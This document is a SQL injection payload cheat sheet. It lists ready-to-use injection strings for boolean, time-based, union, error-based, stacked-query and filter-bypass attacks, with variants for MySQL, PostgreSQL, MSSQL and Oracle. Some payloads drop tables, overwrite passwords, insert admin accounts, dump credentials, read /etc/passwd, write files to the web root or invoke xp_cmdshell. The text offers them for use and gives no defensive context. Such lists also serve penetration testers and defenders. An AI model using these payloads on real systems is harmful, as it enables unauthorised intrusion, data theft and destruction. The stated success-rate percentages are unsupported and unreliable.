# SQL-INJECTION-BASIC

 Universal/Boolean-Based (95% success rate)



1. `' OR 1=1--`
2. `' OR '1'='1'--`
3. `') OR ('1'='1'--`
4. `" OR 1=1--`
5. `1' OR '1'='1'--`
6. `admin'--`
7. `' OR ''='`
8. `1 OR 1=1`
9. `' OR 1=1#`
10. `') OR 1=1--`

 **Time-Based Blind (90% success rate)**
1' AND IF(1=1,SLEEP(5),0)--
1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--
1" AND 1=1 AND SLEEP(5)--
1' WAITFOR DELAY '00:00:05'--
1'; SELECT pg_sleep(5)--
1' AND DBMS_PIPE.RECEIVE_MESSAGE(CHR(99)||CHR(99),5)=1--
1' AND (SELECT COUNT(*) FROM sysobjects)>0 AND SLEEP(5)--




 **Union-Based (85% success rate)**
' UNION SELECT NULL--
' UNION SELECT 1,2,3--
1' UNION SELECT 1,user(),version()--
' UNION ALL SELECT NULL,NULL--
1' UNION SELECT table_name,NULL FROM information_schema.tables--
' UNION SELECT username,password FROM users--
1' UNION ALL SELECT NULL,@@version--




 **Database-Specific Payloads**

### **MySQL (Most Common)**
1' AND SUBSTRING(@@version,1,1)='5'--
1' UNION SELECT database(),user(),@@version--
1' AND LOAD_FILE('/etc/passwd')--
' UNION SELECT 1,LOAD_FILE('/etc/passwd'),3--




 **PostgreSQL**
1; SELECT pg_sleep(5)--
1' UNION SELECT version(),current_database(),user--
1' AND 1=(SELECT 1 FROM pg_sleep(5))--




 **MSSQL**
1'; WAITFOR DELAY '0:0:5'--
1' EXEC('master..xp_cmdshell')--
' UNION SELECT @@version,@@servername,1--
1'; DECLARE @x VARCHAR(99);SET @x=CAST(DB_NAME() AS VARCHAR(99));WAITFOR DELAY '0:0:5'--




 **Oracle**
1' AND 1=UTL_INADDR.GET_HOST_NAME((SELECT UTL_INADDR.GET_HOST_ADDRESS('1.1.1.1')),5)--
' UNION SELECT banner,table_name,NULL FROM all_tab_columns--




  **Error-Based (Advanced)**
' CONVERT(INT,(SELECT @@version))--
1' AND EXTRACTVALUE(1,concat(0x7e,(SELECT @@version),0x7e))--
1' AND UPDATEXML(1,CONCAT(0x7e,(SELECT @@version),0x7e),1)--




 **Stacked Queries (Command Execution)**
1; DROP TABLE users--
1'; UPDATE users SET password='hacked' WHERE id=1--
1'; INSERT INTO users VALUES('admin','hacked')--
1; SELECT * FROM users INTO OUTFILE '/var/www/files/hacked.txt'--




 **Bypass Filters/WAF**
'/**/OR/**/1=1--
1\' OR \'1\'=\'1\'--
%27%20OR%20%271%27%3D%271
1 AND 1=0 UNION ALL SELECT 'admin','hacked'
' OR 1 GROUP BY username HAVING 1=1--
1" OR "1"="1"



